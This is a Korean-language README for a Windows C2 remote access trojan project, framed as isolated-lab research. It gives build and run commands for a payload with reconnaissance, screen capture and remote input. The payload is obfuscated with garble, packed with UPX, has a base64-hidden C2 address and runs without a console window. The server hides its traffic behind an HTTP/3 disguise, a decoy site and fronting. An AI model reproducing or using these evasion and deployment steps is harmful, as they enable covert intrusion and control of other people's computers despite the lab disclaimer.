# Windows C2-RAT

Windows 실험용 payload와 Linux/Kali 제어 서버로 구성된 원격 관리 연구 프로젝트입니다. 네트워크 프로토콜, 화면 스트리밍, 원격 입력, Windows 시스템 제어를 격리된 테스트 환경에서 검증하는 것을 목적으로 합니다.

> **주의:** 이 프로젝트는 본인이 소유하거나 명시적인 허가를 받은 격리된 실험 환경에서만 사용하세요. 제3자의 시스템, 네트워크 또는 데이터에 접근하거나 지속성을 확보하는 용도로 사용하지 마세요.

## 구성

| 경로 | 설명 |
| --- | --- |
| `payload/` | Windows AMD64 클라이언트 payload |
| `server/` | Linux/Kali 제어 서버와 웹 UI |
| `protocol/` | 암호화 및 HTTP/3 프로토콜 |
| `server/web/` | 서버에 포함되는 웹 UI 및 noVNC 자산 |
| `dist/` | 빌드 결과물 |
| `Makefile` | 빌드와 테스트 명령 |

## 주요 기능

- 호스트, 사용자, 운영체제, IP, 프로세스 정보 조회
- 요청 기반 화면 캡처 및 브라우저 스트리밍
- 키보드·마우스 입력 전송
- 실험용 Windows 설정 제어
- HTTP/3(QUIC)로 위장한 단일 세션 채널
- 세션별 AES-GCM 암호화
- garble과 UPX를 이용한 payload 난독화

## 요구사항

- Go `1.26.3` 이상
- Linux/Kali 빌드 환경
- Windows AMD64 테스트 VM
- payload 난독화에 `garble` (`go install mvdan.cc/garble@v0.17.0`)
- payload 압축에 `upx`

의존성은 `go.mod`에서 관리합니다.

### garble 준비

`garble`은 GOROOT가 모듈 캐시 안에 있으면 링커 패치를 만들지 못하고 실패합니다. `go env GOROOT`가 `go/pkg/mod/golang.org/toolchain@...`를 가리키면 툴체인을 캐시 밖으로 복사해 PATH 앞에 두세요.

```bash
cp -a "$(go env GOROOT)" ~/sdk/go1.26.3
export PATH=~/sdk/go1.26.3/bin:"$(go env GOPATH)/bin":$PATH
export GOTOOLCHAIN=local
```

## 빌드

기본 payload 서버 주소는 `192.168.204.128`입니다. 다른 주소를 사용하려면 `SERVER`를 지정하세요.

```bash
# payload와 서버 모두 빌드
make SERVER=192.168.204.128

# 개별 빌드
make SERVER=192.168.204.128 payload
make server
```

빌드 결과:

- `dist/test.exe`: Windows AMD64 payload
- `dist/c2server`: Linux AMD64 서버

`payload` 빌드는 `garble`로 난독화한 뒤 `upx`로 압축합니다. 순서는 난독화 → 압축이며, `garble`의 `-literals`는 `-ldflags -X`로 주입한 문자열을 난독화하지 않아 C2 주소가 평문으로 남으므로 `SERVER` 값은 base64로 인코딩해 주입하고 payload가 실행 시 디코딩합니다.

`garble`이 설치되어 있지 않으면 개별 Go 명령으로 난독화와 압축 단계를 제외해 빌드할 수 있습니다. `make`는 `garble`이나 `upx`가 없으면 설치 안내를 출력하고 중단하며, 다음처럼 해당 단계만 건너뛸 수 있습니다.

```bash
# 난독화 없이 빌드
make GARBLE=go GARBLE_FLAGS= payload

# 압축 없이 빌드
make payload UPX=
```

개별 Go 명령으로 직접 빌드하려면 다음과 같습니다.

```bash
mkdir -p dist
GOOS=windows GOARCH=amd64 go build -trimpath \
-ldflags "-s -w -H windowsgui -X main.defaultServer=192.168.204.128" \
-o dist/test.exe ./payload
```

난독화만 직접 실행하려면 다음과 같습니다.

```bash
mkdir -p dist
GOOS=windows GOARCH=amd64 garble -literals -tiny build -trimpath \
-ldflags "-s -w -H windowsgui -X main.defaultServer=$(printf %s 192.168.204.128 | base64 -w0)" \
-o dist/test.exe ./payload
upx --best --lzma dist/test.exe
```

`-literals`는 문자열 상수를 모두 난독화하는 대신 압축 결과를 약 2.0MB에서 약 4.7MB로 키웁니다. 크기를 우선하려면 `GARBLE_FLAGS=-tiny`로 빌드하세요.

## 실행

서버에서 다음과 같이 실행합니다.

```bash
./dist/c2server -h3 :443 -tls :443 -http 8080
```

옵션:

| 옵션 | 기본값 | 설명 |
| --- | --- | --- |
| `-h3` | `:443` | HTTP/3(QUIC) 수신 주소 |
| `-tls` | `:443` | decoy 사이트 TCP 주소 (`0`이면 비활성) |
| `-front` | `""` | 프런트 도메인 (기본: 서버 IP 기반 sslip.io) |
| `-cert` | `""` | TLS 인증서 파일 (선택) |
| `-key` | `""` | TLS 키 파일 (선택) |
| `-http` | `8080` | 웹 UI 포트 |

웹 UI는 서버의 `http://<server-address>:8080`에서 확인합니다.

payload 주소를 실행 시 지정할 수도 있습니다.

```text
test.exe -server 192.168.204.128
```

서버는 UDP/443(HTTP/3)과 TCP/443(decoy 미러)을 사용하므로, 실험 환경의 방화벽과 VM 네트워크 설정에서 해당 포트를 허용해야 합니다.

### 운영 시 주의

- **자체 서명 인증서**: `-cert`/`-key` 없이 실행하면 서버가 프런트 SAN으로 자체 서명 인증서를 생성합니다. 이때 브라우저는 인증서 경고를 표시합니다. 실제 도메인을 쓰려면 `-cert`/`-key`로 유효한 인증서를 지정하세요.
- **동시 업그레이드**: 서버와 payload는 함께 업그레이드해야 합니다. 두 버전 사이에 와이어 호환성은 없습니다(예: DNS 경로를 제거한 서버는 그 이전 payload와 통신할 수 없습니다).

## 테스트

```bash
make test
```

테스트 명령은 protocol/server 패키지의 정적 검사와 테스트, Windows payload의 정적 검사를 수행합니다.

## 정리

```bash
make clean
```

`dist/` 아래의 빌드 결과물을 삭제합니다.
